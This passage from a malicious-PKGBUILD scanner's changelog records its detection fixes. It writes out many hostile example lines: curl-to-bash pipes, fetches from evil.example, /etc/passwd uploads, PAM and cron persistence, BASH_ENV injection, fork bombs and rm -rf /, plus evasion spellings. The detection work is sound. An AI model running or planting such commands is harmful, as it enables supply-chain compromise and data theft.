  in place of an algorithm: the field lives in a JSON file no rule reads, so
  what executes is chosen by the data rather than written in the recipe, and
  a reviewer sees a config lookup. `yq`, `tomlq`, `xmlstarlet sel`,
  `xmllint --xpath`, `sqlite3 .read` and the `json.load`/`JSON.parse`
  interpreter forms join the same arm. Reading a data file without running
  the result stays quiet.

- **A hook flag carries code like an environment variable does.** X014's
  carrier is "a setting whose value is code", and a command-line flag is the
  same carrier with a different spelling: `restic --option pre-exec=`,
  `borg --pre-hook`, `rsync -e "ssh -o ProxyCommand=…"`. The tool runs the
  value; the recipe only names it.

- **`KEY=value` means two different things in two kinds of file.** In a
  shell file the value goes into the variable table and is matched where it
  is *used*, so folding the line away is right. In a systemd unit or a
  `.desktop` file there is no later use - the value **is** the command - and
  folding it away removed the line from matching altogether:
  `ExecStart=/bin/sh -c "curl ... | bash"` produced no candidate at all, so
  no resolved rule ever saw it.

  That one root cause accounts for most of an audit family spanning seven
  rounds - config-carried command values in systemd units, `.desktop` files,
  rsyslog, syslog-ng, dnsmasq, xinetd, logrotate, NetworkManager dispatcher
  scripts and cron entries. The fix is a file test, not fifty directive
  names: outside a shell file, a `KEY=` line stays a candidate.

- **Authentication and session hooks are persistence.** R054 gained
  `pam.d`, `NetworkManager/dispatcher.d`, `xinetd.d`, `init.d`/`rc.d`,
  `rc.local` and `logrotate.d`: a PAM line runs on every authentication, a
  dispatcher script on every network change, an xinetd entry on every
  connection. Each appears in zero of the 3,246 benign diffs - a package
  that needs one ships it as a declared source file, which R054 reads either
  way.

- **A redirect makes a line a write, not a message.**
  `echo "session optional pam_exec.so /opt/e.sh" >> "$pkgdir/etc/pam.d/…"`
  was classified as something addressed to a reader, which is how a recipe
  ordinarily appends to a system config. The first attempt searched the
  whole line for `>` and put back a false positive this changelog already
  records - `echo "==> sudo pacman -S qemu"` contains one as punctuation.
  The check now looks only outside quotes, and is a scan rather than a
  regex: the obvious pattern backtracks catastrophically with no redirect
  present, at 942 ms on a full-length line.

- **Tracking what cannot be read.** The upstream-payload gap is real: a
  checksummed tarball's bytes are not in the diff, so a recipe can look
  untouched while the code it builds is replaced. What *is* in the diff is
  the carrier's **identity**, and a change to that under a stable version is
  the observable form of the swap. R079 already applied that reading to a git
  ref and C001 to a checksum; three carriers had no such claim.

  `C008` (HIGH) claims a **submodule gitlink** or a **Git-LFS object id**
  moving while `pkgver` does not - each names content the repository does not
  contain, so moving one is a content change with no content in the diff.
  `C009` (INFO, weight 0) reports the same move alongside a version bump, so
  the pair is visible rather than only the alarming half.

  The third carrier needed no new reading at all. git emits *no diff body*
  for a binary, so a committed ELF being replaced produced an empty diff and
  R118 reported the same thing either way - it claims the file's presence,
  not its identity. A git blob id is a content hash and both trees are
  already open, so comparing them answers "did this file change" exactly
  without opening either version. Replaced fires; untouched and newly-added
  stay silent.

  This does not close the upstream gap, it changes what the gap costs: a swap
  must now happen either under a new version, where a reader is looking, or
  under a stable one, where it is claimed. A first analysis has no previous
  identity to compare against, and a legitimate release containing a payload
  is indistinguishable from an ordinary update - those remain out of reach by
  construction.

- **X015: work scheduled to run after the build.** A package *declares*
  units and timers as files, which pacman installs and an administrator
  enables; R054 claims those and a reader can see them. Running `crontab -`,
  `systemd-run`, `at`, `incrontab` or `systemctl start` during the build is a
  different act - it registers work on the machine doing the building, now,
  outside anything pacman records or can remove. The scheduled command is
  usually a path the recipe just wrote, so the chain reads as *fetch, write,
  arrange to run later*, and every arm of it stopped at R061's
  undeclared-fetch HIGH because the run never happens on a line any execution
  rule reads. `systemctl enable` is deliberately absent: an `.install`
  scriptlet enabling its own unit is ordinary packaging.

- **A driver's command argument is still an execution.** `expect -c "spawn
  bash s.sh"`, `script -qfc "bash s.sh"`, `tmux new-session -d "..."`,
  `screen -dmS x bash s.sh`, `find ... -exec bash {} +` and
  `xargs -I{} bash {}` all run a command the execution patterns never saw,
  because what they matched was the driver's own name. The command text is
  now re-scanned with the same vocabulary - once, not recursively, since a
  driver running a driver is not a shape worth unbounded re-entry on
  attacker text. For `find` the `{}` resolves through the `-name` pattern;
  for `xargs` it resolves through the left-hand side of the pipe, because a
  bare `*` would name every file and so claim nothing about any of them.

- **Executing from a clone pairs with the clone.** A checkout names a
  *directory*, and everything under it came from the remote, so the pairing
  is by prefix rather than by filename: `git clone URL r` then `bash
  r/run.sh` is a fetch and an execution of what it fetched. `make -C r`
  needed one step more - `-C` had been excluded from the implicit-input arm
  on the reasoning that it "names the input explicitly", but it names a
  *directory*, not a file, so the implicit input still applies relative to
  it.

- **Container and object stores were the widest remaining blind spot.**
  `docker pull evil/img && docker run evil/img` fetches a filesystem and
  executes its entrypoint; `snap` and `flatpak` install and then run confined
  applications; `helm` applies charts that carry hooks; `lxc launch` starts a
  container from an image. None of them names a URL, which is why the fetch
  inventory never saw them - but "resolve a name from a registry and run what
  comes back" is exactly what X011 already claims, so they belong there.

  The object stores are the same fact with a different notation: `s3cmd get
  s3://…`, `aws s3 cp`, `rclone copy remote:/…`, `ipfs get <cid>`,
  `git lfs pull`. Where the address carries a scheme, R061 attributes it as
  before. Where it is opaque - a content identifier, a remote name - there is
  no URL to quote, so the honest claim is the *pairing*: the fetch writes a
  file and the next line runs it, which R137 now sees because these clients
  name their destination positionally or with `-o`.

- **Fullwidth Latin is a whole homoglyph alphabet.** `ｃｕｒｌ` renders as the
  real name and executes as one that does not exist. U+FF01-U+FF5E folds onto
  ASCII by a fixed offset of 0xFEE0, and the confusable table listed only the
  handful of individual lookalikes that had been reported. Generated rather
  than enumerated, because the mapping is arithmetic and ninety-four
  hand-written entries invite one to go missing. It now scores the same 60 as
  the Cyrillic spelling that was already caught.

- **X014: an environment variable whose value is code.** X012 covers a
  toolchain *path* redirected into the source tree - which binary the next
  compile step invokes. This is the other half. `BASH_ENV` and `ENV` are
  sourced by every non-interactive shell that bash or sh starts, so setting
  one makes every later `bash -c`, every sub-make recipe line and every
  helper script run the named file first; `PROMPT_COMMAND`, `PS0` and `PS4`
  are evaluated as commands; `BASH_FUNC_x%%` smuggles a whole function
  through the environment; `GIT_SSH_COMMAND`, `LESSOPEN` and `LD_AUDIT` are
  run by the tools and the loader that read them. The assignment *is* the
  execution. It stands down on the inert values that make one of these quiet
  rather than active (`PAGER=cat`, `EDITOR=true`), and none of the covered
  variables appears in the benign corpus.

- **A `for` loop was only the most visible binding.** The positional form
  (`set` with a `"$srcdir"/*.sh` argument list)
  puts the same glob into `$1` and `$@`, `A=(*.sh)` into an array cell, and
  `mapfile -t A < <(ls *.sh)` fills one from a pipeline - and the execution
  is `bash "$1"`, `bash $@` or `bash "${A[0]}"`. Every one of those scored
  zero while the `for` spelling scored 85. Two things had to change: the
  binding forms, and the fact that bindings were computed per *line* when
  the binding and the execution are two statements - so a one-liner was the
  only shape that could ever resolve.

- **`bash -c "$E"` where `E` was assigned earlier.** The same dynamic payload
  as `bash -c "$(...)"` with the substitution moved one line up; R040 saw
  only the inline form. A bare `$NAME` argument is dynamic too, and what
  reaches the pattern unresolved is precisely what the tokenizer could not
  read.

- **Run-a-remote-module verbs.** `cargo script <url>`, `bun x <url>`, `pkgx
  <url>`, `uvx <url>` and `nix run` fetch and execute in a single word with
  no install step to notice - the one-shot runner class again, one ecosystem
  further on.

- **A sandbox is a wrapper like any other.** `bwrap --ro-bind / / bash s.sh`
  executes `s.sh` exactly as `bash s.sh` does, and the fetch that wrote it
  paired with nothing - `chroot`, `bwrap`, `firejail`, `nsjail`, `unshare`,
  `proot` and the container entrypoints all left the chain at 50. They take
  *positional* arguments (`chroot /tmp/root`, `bwrap --ro-bind / /`), so the
  flags-only wrapper form could not reach the executor past them; the
  vocabulary now carries both shapes.

  This was the third time a second copy of a shared list drifted:
  `delivery._EXEC_PREFIX` was its own wrapper inventory, so additions to
  `config.EXEC_WRAPPER` reached R001's pipe arm and not R137's pairing. It
  reads the shared definition now, and a test asserts it.

- **A keyring is a trust root.** X013 gains `gpg --import`, `--recv-keys`,
  `pacman-key --add`, `apt-key add` and `rpm --import`: importing a key makes
  every later signature check pass against it, which is the same substitution
  as replacing a CA bundle with verification left switched on, so it reads as
  diligence.

  It stands down on the pattern a signature-verifying package actually uses -
  `gpg --homedir="$dir" --import "$srcdir/maintainer.gpg"` - where the key
  arrives through `source=()`, so makepkg checksums it and the diff shows any
  change. The one benign-corpus hit was exactly that shape. A key *fetched* at
  build time is not covered by that chain, and R061/R137 claim the fetch on
  its own line.

- **`ld.so.conf.d` belongs in the persistence surface after all.** A directory
  added to the loader search path is code loaded into every process that
  starts afterwards. It was excluded in a first pass that measured five paths
  together and read the aggregate as if it applied to each; measured on its
  own it appears in **zero** of the 3,246 benign diffs. `tmpfiles.d`,
  `udev/rules.d` and `modprobe.d` stay out on their own numbers.

- **A loop was a blind spot in two separate places.** `for f in *.sh; do
  bash "$f"; done` executes every committed helper, and neither half of that
  was read: `do` was not treated as introducing a command, so the loop body
  produced no execution at all, and a loop variable or glob names a *set* of
  committed files, which an equality test against the manifest could never
  match. The literal spelling scored 85 and every loop spelling scored 0.
  Both are fixed - `do`/`then`/`else` are command positions in shell grammar,
  a variable and a `*` are the same wildcard for matching, and a bare loop
  variable resolves through its `for ... in` binding. A pattern that would
  match everything still claims nothing, because it names nothing.

- **A directory paired with another directory.** Two empty basenames compare
  equal, so `install -d "$pkgdir/usr/share/icons/"` and an unrelated `/opt/`
  read as "writes /usr/share/icons/ and then executes it" - a Critical on a
  package installing icons. A directory is not a payload whichever verb
  created it, and the filter is applied once for every write arm rather than
  guarded per arm.

- **An upload was described as a download.** R061 claimed `curl -T
  /etc/passwd ftp://host` as an undeclared *download*, which is the wrong
  direction for the one operation that takes data off the machine; R087 read
  a host list only, so an upload anywhere but a drop host was never claimed
  as one. R087 gains a second condition - and deliberately not "any host":
  `tests/test_gap_rules.py` pins the design principle that the rule is
  "defined by an auditable host list, not by a guess about what an endpoint
  is for", so the addition is a second auditable list, of paths no build
  artifact lives at (`/etc/`, `~/.ssh/`, `$HOME/`, `/root/`, `/proc/`). A
  build sends nothing off the machine; one reading from outside its own tree
  is not uploading a build artifact. `curl -F file=@report.json
  https://ci.example.com` stays quiet under both.

- **A `NameError` on the full-AUR property path.** A sweep replacing
  `.splitlines()` with the tokenizer's `split_lines()` renamed the receiver
  instead of the call: `new_pkgbuild.splitlines()` became
  `new_split_lines(pkgbuild)`. That is a live crash on every property
  extraction with no `.SRCINFO` to prefer - the fallback the function exists
  to provide - and nothing exercised it, so the suite stayed green. Found by
  `ruff`'s undefined-name check rather than by a test, which is the useful
  detail: a rename that produces a valid-looking call is invisible to
  everything that does not run it.

- **R054 claimed cron and system units; the rest of the autostart surface
  was silent.** A `.desktop` in `xdg/autostart` starts with the session, a
  systemd **user** unit starts with the user's login (no root required, and
  if anything more reliable than a system unit - it had been pinned in a test
  as *non*-persistence), `profile.d` and `bash.bashrc.d` run in every new
  shell, `Xsession.d` at graphical login, a D-Bus policy grants a service the
  right to be activated on demand, and `sudoers.d` decides who may become
  root. All of them are claimed now.

  Two things were deliberately left out after measuring. `/usr/share/
  applications` is where every GUI package puts its menu entry - it runs when
  the user clicks it, which is not persistence - and `tmpfiles.d`,
  `sysusers.d`, `udev/rules.d`, `modprobe.d` and `ld.so.conf.d` are what
  ordinary driver and library packages ship; including them fired on 30
  benign packages and would have made the rule mean "this package installs
  files".

  Widening it also exposed that the rule matched a path *mention* rather than
  a write: `if [[ -f /etc/profile.d/cuda.sh ]]` tests for a file rather than
  planting one. A write verb is now required, which removed a pre-existing
  false positive - the benign flag rate ends one *below* where it started.

- **Verification was checked on one checksum array out of seven.**
  `detect_checksum_changes` read `sha256sums` alone, on the reasoning that it
  is makepkg's default. makepkg verifies with whichever array the package
  declares, and modern AUR packages increasingly ship `b2sums`, so the default
  was becoming the minority case: `b2sums=('SKIP')` disabled verification and
  reported `unchanged`, which is R004 not firing at all. Every array counts
  now, and a SKIP anywhere wins over a hash elsewhere - the array carrying
  SKIP is the one that stopped verifying a source.

  Widening it exposed a second defect underneath. The justification checks
  (`is_skip_justified`) anchored on *added* lines, so a `-git` package whose
  `source=(git+...)` sat on an unchanged context line had its mandatory SKIP
  read as unjustified. That was invisible while only `sha256sums` was read,
  because these packages carry `b2sums` or `md5sums`. A VCS source is a fact
  about the package whether or not this diff changed the line; removals still
  justify nothing. Net effect on the locked benign corpus: 26 spurious HIGHs
  became 6, and those six are genuine - remote tarballs from `deb.debian.org`,
  `dl.discordapp.net` and GitHub releases with verification switched off.
  Flag rate 377 -> 384.

- **A recipe that installs packages.** `pacman -U ./evil.pkg.tar.zst` inside
  `build()` installs a package as root, scriptlets and all, and `pacman -S`
  downloads one first. R081 claims *foreign* package managers in install
  hooks; pacman is not foreign and a build function is not a hook, so this
  fell between the two - a recipe has no business installing packages, since
  makepkg resolves `depends` for that. X011 covers them, and the local-path
  stand-down that mitigates `pip install .` deliberately does not apply: for
  the distribution's own tools a leading `./` means a local package installed
  as root, not an artifact this recipe just built.

- **A companion referenced by a pattern was never read.** `for i in 1 2 3; do
  bash r$i.sh; done` and `for f in *.sh` name a *set* of committed files, and
  companion selection tested for a literal name - so a payload split across
  `r1.sh`, `r2.sh` and `r3.sh` was committed, executed, and never scanned. A
  variable and a `*` are the same wildcard for this purpose. A reference that
  would match everything (`bash "$f"` alone) selects nothing, because it names
  nothing.

- **`cvs` and its root notation.** `cvs -d :pserver:host:/repo checkout` names
  a remote in a form that is neither a URL nor an ssh address, and the client
  pattern swallowed the root between the verb and the command - so looking
  only at the text *after* the client found nothing.

- **A build driver is an execution of its input file.** `curl -o Makefile URL`
  followed by `make` fetches a script and runs it, and neither half was paired
  with the other: `make` matched no execution pattern, and `Makefile` sat in
  the benign-artifact exemption - which claims "this file came with the
  project" and was reading the filename instead of the provenance. The same
  correction the committed-`configure` case needed. `make -f zz.mk`,
  `cmake`, `ninja` and `meson` resolve their input the same way.

- **A fetch with no destination still writes a file.** `wget URL` saves the
  URL's basename and `curl -O URL` asks for exactly that, so the file the next
  line ran was never written down anywhere and R137 had nothing to pair.
  `curl -O` also takes no argument, and reading the URL after it as a
  destination produced a path like `https:/e.x/x.sh`.

- **`conflicts=` had no counterpart to `replaces=`.** All three fields insert
  a package in front of a name the ecosystem relies on: `provides` and
  `replaces` claim to *be* it, and `conflicts` makes pacman refuse to install
  it alongside - which removes the real package just as effectively.
  `replaces=('firefox')` scored HIGH and `conflicts=('firefox')` scored
  nothing. Symmetric now, with the own-variant suppression that the other two
  already had, and no change on the benign corpus.

- **A heredoc's destination can be named on either side of the delimiter.**
  `bash <<EOF` puts it before and `cat <<'EOF' | sh` puts it after; only the
  left half was read, so the piped form - which is how the shape is usually
  written - stayed classified as data.

- **`scp host:/x.sh` is a remote read.** The user part is optional, and
  requiring `@` left the fetch unattributed while R137 paired the write with
  its execution. The host must carry a dot, or every `make target:` reads as a
  remote.

- **A comment was claimed as live code.** `# curl ... | bash` scored R001
  CRITICAL and R061 HIGH - 85, a Critical band - on a line that runs nothing.
  Comments were filtered for raw-line rules by `filter_raw_lines` and not for
  resolved ones. `tests/test_injection_surface.py` had pinned this explicitly
  as *"pinned, not endorsed ... so that a change to it is a decision rather
  than a surprise"*; this is that decision. A rule whose target is the reader
  rather than the shell opts back in with `include_comments`, which is what
  R012 and R013 do.

- **A byte-order mark was a FATAL finding.** R013 claims U+FEFF wherever it
  appears, so a PKGBUILD saved by an editor that writes a BOM scored
  100/Critical - the maximum severity this tool has - for its encoding. A BOM
  is an encoding artifact when it opens a line and a zero-width character in
  code anywhere else, and mid-line stays claimed: `make\ufeffinstall` displays
  as two words and runs as one.

- **`x=` and `x=''` were different assignments.** The value was required, so
  the empty form was never recorded - and bash expands `ba${x}sh` to `bash`.
  X002 also gained the spliced form: every shape anchored the variable at the
  start of the word, so `${D}url` was claimed and `ba${x}sh` was not. That is
  the *only* word-splitting spelling that runs; `ba<TAB>sh` and
  `ba<U+3164>sh` are "command not found", verified against bash itself.

- **Companion selection required a literal name, and skipped `.install`.**
  `npm install` reads package.json without the recipe naming it, and
  `cargo build` compiles build.rs - the records whose contents actually run
  were exactly the ones excluded. A `.install` scriptlet runs as root and is
  the most consequential text in an AUR package; a hook committed in an
  earlier commit was never read, so `post_install() { curl ... | bash; }`
  scored 15 for the attribute change and nothing for the payload.

- **A path traversal read as a different directory.** The shell does not
  collapse `..` - the kernel does, when the file is opened - so
  `"$pkgdir"/lib/../etc/cron.d/y` writes into `/etc/cron.d` while every rule
  anchored on `$pkgdir/etc/cron.d/` read a path into `/lib`.

- **`_NETWORK_FETCH_RE` was quadratic.** It paired a client with a URL across
  a lazy span, which on any line holding a client and no address retried
  every split point: a full-length hostile line measured 304 ms, and the
  regex-safety audit refused the pattern. Replaced by two anchored searches
  and a position comparison, which also let the address be an ssh remote
  (`git clone git@evil.example:r.git`) rather than only an `http(s)://` URL.

- **The decoder alphabet had one spelling per operation.** X001 claimed
  base32/basenc/uudecode/openssl/xxd/tr and, after the previous entry,
  compression - on the reasoning that they "decode the same payload into the
  same shell". The zip family reads a member to stdout with verbs that look
  nothing like a decompressor flag, and decryption is decoding too:
  `unzip -p p.zip | bash`, `funzip`, `ar p`, `unrar p`, `gpg -d` and
  `gpg --decrypt` all intersected no rule at all. `basenc` was worse than a
  gap - its arm required `--algorithm` *before* `-d`, so reversing two flags
  on the same command took a CRITICAL to nothing. All now fire.

- **The write tracker knew only what the shell itself does.** R121/R124
  recognised `cat`, `tee`, `printf`, `echo` and shell redirects, so every
  other way of putting decoded bytes in a file left the write unseen and the
  `bash s.sh` on the next line paired with nothing. Three distinct escapes,
  all now tracked: an output *flag* (`openssl enc -d -in p.enc -out s.sh`,
  `gpg -d -o`), a redirect from a producer that was not on the list
  (`gzip -dc p.gz > s.sh`, `funzip`, `xxd -r`, `unzip -p`), and an interpreter
  one-liner (`python3 -c "open('s.sh','w').write(...)"`,
  `node -e writeFileSync`). `dd of=X if=Y` failed for a third reason - the
  destination was read as the *last token* on the line, so the canonical GNU
  flag order was parsed as writing to `if=Y`.

  The producer list is deliberately the decoder alphabet rather than "any
  command that writes". `make > build.log` writes a file and is not a
  payload, and `-o` is among the most overloaded flags there is: `gcc -o`
  names an output, `install -o root` names an owner.

- **`curl -Lo` and `wget -qO` never paired with the execution.**
  `_FETCH_OUTPUT_RE` required the output flag to stand alone, and the
  clustered forms are the ones people actually type. With an undeclared URL
  the R061 backstop still fired, but with a *declared* source R061 stands
  down and the whole fetch-then-execute chain ran under a score of 25. The
  cluster must end in the output letter, which is the one whose argument
  follows.

- **An interpreter that decodes and executes in one expression.**
  `python3 -c 'exec(b64decode("..."))'`, `perl -MMIME::Base64 -e 'eval(...)'`
  and `node -e 'eval(atob(...))'` have no pipe for X001 to anchor on and no
  shell word for X002 to read - both the decode and the exec are inside the
  quoted script, which is the point of writing it that way. Covered now,
  including the leading-flag form (`perl -MMIME::Base64 -e`), because
  anchoring on the interpreter's next token would have made a module import
  an escape.

- **An alias is a rename, and every fetch rule keyed on the name.**
  `alias dl='curl -fsSL'` followed by `dl URL | bash` removed the downloader
  from R001, R010, R061 and R137 at once while bash ran the identical
  pipeline. The variable form (`CMD=curl; $CMD ...`) was already resolved by
  the tokenizer, so leaving aliases alone made the harder-to-read spelling
  the safer one. The tokenizer now builds an alias table beside the variable
  table and expands in command position only - bash expands an alias as the
  first word of a simple command, and expanding it in argument position
  would invent text the shell never produces.

  It had to be added in *two* places. `_resolve_added_lines` and
  `tokenize_and_resolve_indexed` are parallel resolvers, and the second is
  what feeds every `match_target = "resolved"` rule including R001; fixing
  one would have been the same defect the aliases exploit - a spelling one
  path understands and the other does not.

- **A committed `configure` was exempt because of its name.** R124's
  benign-artifact list says "this is the project's own build flow", which is
  true of an autotools `configure` inside the extracted tarball and false of
  one committed to the AUR repository and named in no `source=()`. The
  exemption now asks where the file came from rather than what it is called.

- **A stale `rules.toml` cost detection and only one command said so.** The
  drift report added above was reachable only from `config sync-rules`, which
  nobody runs unprompted. `trustsight status` now carries a "Rule patterns"
  row and, when patterns are stale, says what it costs: those rules detect
  less on this install than their documentation describes.

- **A committed companion file over the read budget was dropped in silence,
  and one padded file starved every companion after it.** `analyze_package`
  promises that a companion's "committed content is scanned with the same
  rules"; past `MAX_COMPANION_BYTES` (64 KiB) that stopped holding and nothing
  recorded it, so a payload in the tail of a committed `Makefile` scored
  identically to a package with no companions at all - which is what
  [B2](security-design/security-model.md#b2-an-unflagged-verdict-is-never-issued-for-an-analysis-that-was-incomplete)
  forbids.

  The skip was also a `break`, not a `continue`, and the budget was a single
  pool drained in sort order. Since the attacker names both files, they choose
  the order: a large benign `aaa-pad` consumed the budget and ended the loop,
  and the payload in `zz.mk` was never read despite being tiny. Companions now
  get an equal share of the same total budget, so no one file decides how much
  the others get; an oversized file has its head read within that share instead
  of being dropped whole; and anything cut raises a `companion_truncated`
  coverage gap. Spends no more bytes than before.

  A hardening test claiming "the oversized blob's data must never be read" had
  been passing without ever reaching the size check - its fake tree was a list,
  and `_top_level_blob` subscripts by name, so the function returned early
  every time. Fixture fixed; the ordering it pins is now actually exercised.

- **The list that silenced a rule was wider than the list that caught.** R061
  stands down when it believes R001 owns a line, and it made that call with an
  executor vocabulary R001 had never seen: `curl url | ksh -s` silenced R061
  and then fell straight through R001, turning a CRITICAL into a LOW. Six
  copies of the list existed - R001/R002 knew `bash|sh|python|zsh|dash|busybox
  sh`, R127 knew `bash|sh|zsh|dash`, `_PIPE_TO_SHELL_RE` knew a sixth spelling
  - and they had been edited separately. There is now one definition
  (`config.SHELL_EXECUTOR` / `SCRIPT_EXECUTOR` / `ANY_EXECUTOR`), substituted
  into the rule TOML rather than transcribed into it, covering ksh, mksh,
  pdksh, yash, posh, ash, busybox ash, perl, ruby and node. All sixteen
  executors now score 65/High where seven of them scored 5-25. Benign corpus:
  R001, R002, R040 and R127 fire on **zero** of 3,246 diffs.

- **A compressed payload needed no encoder at all.** X001 claimed
  base32/basenc/uudecode/openssl/xxd/tr on the reasoning that they "decode the
  same payload into the same shell". Compression is the same sentence with less
  work for the attacker: `gzip -dc payload.gz | bash` carries no alphabet a
  reviewer would notice, and a `.gz` in `source=()` reads as an ordinary
  archive. Twelve spellings - gzip/gunzip/zcat, xz/xzcat, bzip2/bzcat, zstd,
  lz4, `tar -xO`, `tar --to-stdout`, `7z -so` - went from scoring 25 to firing
  X001 CRITICAL. Unpacking on its own stays silent, because unpacking is what
  build recipes do; only a shell on the far side of the pipe is the signal.

- **A shipped *pattern* fix never reached an existing install.**
  `drifted_shipped_rules` parsed `pattern` into its field dict and then
  compared every field except it, so `rules.toml` - written once at install
  time - kept its original patterns forever and nothing reported the
  divergence. Both the R001 escape guard and the executor list above would have
  landed that way. `pattern` is now a semantic field like the rest. On the
  development machine this immediately surfaced eight drifted rules, including
  the stale `R007` pattern that had been logging "refusing regex pattern with
  excessive backtracking risk" on every run.

- **A recipe that pins says so; one that does not said nothing.** `P005`
  reports a commit pin and `P006` a tag pin, so a recipe tracking
  `#branch=main` produced no line at all and read exactly like one that pins -
  while makepkg resolves that ref at build time, meaning upstream chooses what
  gets compiled. `P008` states it as a declared fact at weight 0, alongside its
  positive counterparts. Deliberately not a coverage gap: the statement is true
  of every VCS package by design, and raising a gap would move 20.1% of the
  benign corpus (653 of 3,246) into Inconclusive, which buys alert fatigue
  rather than information. Bands are unchanged.

- **Every code rule was keyed to the function a line is *spelled* inside.**
  R051's `pkgver` scope had already been given the call closure; R061, R062,
  R081, R119, R121, R124, R136, R137 and R140 had not. All of them asked "does
  this run during `build()`?" and answered it with "is this line lexically
  inside a function named `build`?" - and the reviewed party writes the
  function names. Moving the fetch one function deeper kept the payload fully
  operational:

  ```bash
  _fetch() { curl -fsSL https://evil.example/x.sh -o "$srcdir/x.sh"; }
  build()  { _fetch; bash "$srcdir/x.sh"; }
  ```

  R061 and R137 both stood down and a Critical read as a Low. Scope now
  follows the call graph for all of them, through any number of hops and
  through `$(...)`, and the graph is built over the whole current PKGBUILD
  rather than the hunk, so a helper added by this diff still connects to the
  `build()` that calls it from outside the visible lines. Cost on the
  3,246-diff locked benign corpus, measured against the shipped ruleset in an
  isolated config: the flag rate does not move at all (377 of 3,246, 11.614%,
  before and after). One diff changes band, Inconclusive to High, and it is a
  real privileged operation - `_fix_sandbox()`, called from `post_install()`,
  running `chmod 4755` on a setuid helper. Malicious recall is unchanged at
  158/175.

- **Two install-hook rules read a printed instruction as a command.** R062 and
  R081 fired on `echo "==> sudo pacman -S --needed qemu virtiofsd"` and on a
  `note` helper quoting `sudo systemctl enable --now rustdesk`. Latent before
  the call closure existed - the `_notes()` helper sat outside every hook
  scope, so the message never reached the rule - and surfaced by it. Both now
  consult the message context the rule engine already computes, which is the
  distinction `_MESSAGE_LINE_RE` was written for.

- **An interpreter is a network client.** R061's fetch pattern listed
  `python -c ... urllib` - not `python3 -c`, which is the spelling every
  current recipe uses, and not perl, ruby or node at all. `curl` and `wget`
  are what a reviewer greps for, so an author avoiding the grep reaches for
  the runtime that is already a makedepend. The arm now covers
  `python[23]? -c`, `-m http|urllib|pip`, `perl -e` with LWP/HTTP::, `ruby -e`
  with Net::HTTP/open-uri and `node -e` with https.get/fetch. It also needed
  its own tail: a shell command ends at `;`, but `python3 -c 'import
  urllib;urlretrieve(url)'` puts a semicolon between the client and its URL as
  a matter of Python syntax, so sharing one `[^|;&]` tail restricted the
  interpreter arm to one-statement scripts. R137 learns the same shapes,
  including where `urlretrieve(url, path)` puts what it downloaded, so an
  interpreter fetch pairs with the later execution of what it wrote.

- **A heredoc into a shell was exempted as if it were data.** `_heredoc_body_indices`
  treats a heredoc body as file content - correct for `cat > x <<EOF`, and the
  reason R121/R124/R136/R137 do not double-fire on a generated payload. But
  `bash <<'EOF'` hands the body to a shell, and the body is then the script
  that runs, so wrapping the recipe in one turned four rules off for every
  line inside. The exemption is now decided per heredoc by where it goes.

- **`make` over a repo-committed Makefile executed undeclared code.** `make`
  names no file on the command line, so no execution pattern ever saw one, and
  `make` sits in R124's benign-artifact exemption because almost every package
  runs it. The question is not the command but the file it reads: a `Makefile`
  committed to the *AUR* repository and absent from `source=()` is code with
  no checksum over it. R136 gained an arm for the implicit input of `make`,
  `cmake`, `ninja` and `meson`, gated on a tree manifest so it never guesses.
  All 14 diffs in the locked benign corpus that commit a build file declare it
  in `source=()`, and the arm fires on none of them.

- **A committed payload larger than the read bound was invisible, and the run
  still reported as complete.** `_collect_tree_files` skipped any blob over
  512 KiB, on the reasoning that a committed payload is small. That is an
  assumption about the attacker, and R118 fires on a committed ELF - a payload
  binary is far likelier to be large than small. `tree_analyzed` meanwhile
  reported True because *some* file had been read, so the incomplete walk
  presented as a complete one, which is exactly what
  [B2](security-design/security-model.md#b2-an-unflagged-verdict-is-never-issued-for-an-analysis-that-was-incomplete)
  forbids. Large blobs are now streamed for their magic bytes, which tightens
  the memory bound from 512 KiB to 64 bytes, and the walk reports whether it
  read everything it was asked for.

  Streaming has a trap of its own that the regression test caught: pygit2's
  `BlobIO` feeds from a worker thread through a `Queue(maxsize=1)` and
  `close()` joins that thread, so reading 64 bytes of a 1 MiB blob and closing
  parks the writer on a full queue forever. The first version of this fix was
  therefore a hang that any committed 1 MiB file would trigger - a worse
  denial of service than the gap it closed. The stream is drained before it is
  closed, and a blob past a 64 MiB ceiling is left unread *and reported*
  unread rather than paid for in linear time the attacker chooses.

- **Three CRITICAL rules could be walked past by typing.** `S001` (fork bomb),
  `S002`/`S003` (`rm -rf /`) and crossfire's `home-default` escape each
  required their pattern pieces within a bounded gap - `{0,120}`, `{0,200}`,
  `{0,80}`. The bound was there for backtracking safety, but it is also an
  instruction: `:(){ true; ...x40 :|:& };:` is the same fork bomb, and it read
  as clean. Each span is now unbounded, with a lookahead assertion where the
  span must give ground and a possessive quantifier where it must not, and the
  growth was measured linear over 4x input rather than assumed.

- **A named rule scope was the reviewed party's to choose.** `scope =
  ["pkgver"]` asks whether code runs during `pkgver`, but it was answered with
  whether the line sits lexically inside a function *spelled* `pkgver`. Moving
  the fetch into a helper - `_v() { curl ...; }` called from `pkgver()` -
  silenced R051, a rename as an evasion and the same shape as the
  `package_x-bin` scope hole fixed earlier. Scope now follows the call graph
  transitively, and it changed the fire rate on the 3,246-diff locked benign
  corpus by exactly zero diffs.

- **A stage that failed reported the same thing as a stage that ran and found
  nothing.** Every swallowing handler in `analysis/` returned a neutral value
  on error, which is indistinguishable from "no finding here": an unbalanced
  quote made `shlex` refuse a whole `source=` array, a git walk that raised
  fell back to comparing HEAD against HEAD - an empty diff, in which every
  rule matches nothing - and the verdict still read UNFLAGGED. Nine such
  handlers now record a `stage_degraded` coverage gap, which forbids an
  unflagged verdict.

  Making the gap mean something required fixing what it exposed. Two shapes
  tripped it on ordinary recipes: a multi-line `source=()` array with trailing
  backslash continuations, and a `#` comment inside such an array containing
  an apostrophe (`# makepkg doesn't understand SSH signatures`). Both are
  handled, and one handler was removed outright - `data.decode(errors=
  "replace")` cannot raise, so the `except` around it could only ever have
  hidden a bug. The gap fires on 0 of 3,246 benign diffs.

- **Two render paths sanitised untrusted text with the weaker helper.**
  `safe_text` is explicit that the boundary is where a value is *rendered*,
  so stored evidence and JSON stay byte-exact. Two paths used
  `unicode.strip_ansi` instead, which removes CSI sequences and leaves C1
  control bytes, BEL and newlines behind. `\x9b2J` is the 8-bit spelling of
  "clear the screen", so an attacker-derived finding reason could repaint
  the terminal, which is precisely the forgery `safe_text` was written to
  prevent. Both spellings look like sanitising at a glance, which is why
  this survived review.

- **Federated IOC values were passed to Rich as bare strings.** `ioc.py`
  did not import `clean` at all and rendered the indicator value, its
  source and its confidence directly. Rich parses a bare `str` as markup,
  so an entry containing `[/]` raises `MarkupError` and **aborts the whole
